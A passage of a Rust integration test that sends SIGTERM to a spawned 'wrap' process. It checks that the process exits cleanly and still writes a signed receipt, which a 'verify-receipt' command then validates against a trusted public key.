    // Keep stdin OPEN (simulating blocked read), then deliver SIGTERM!
    let pid = child.id().to_string();
    let kill_status = Command::new("kill")
        .args(["-TERM", &pid])
        .status()
        .expect("send SIGTERM");
    assert!(kill_status.success());

    let exit_status = child.wait().expect("wait after SIGTERM");
    assert!(
        exit_status.success(),
        "wrap should exit cleanly on SIGTERM after finalizing receipt"
    );
    drop(stdin);

    assert!(
        receipt_path.exists(),
        "SIGTERM must still finalize and write receipt"
    );
    let verify = Command::new(bin)
        .args([
            "verify-receipt",
            receipt_path.to_str().unwrap(),
            "--trusted-pubkey",
            pub_key_path.to_str().unwrap(),
        ])
        .output()
        .expect("verify SIGTERM receipt");
    assert!(
        verify.status.success(),
        "SIGTERM-finalized receipt failed verification: {}",
        String::from_utf8_lossy(&verify.stderr)
    );
}
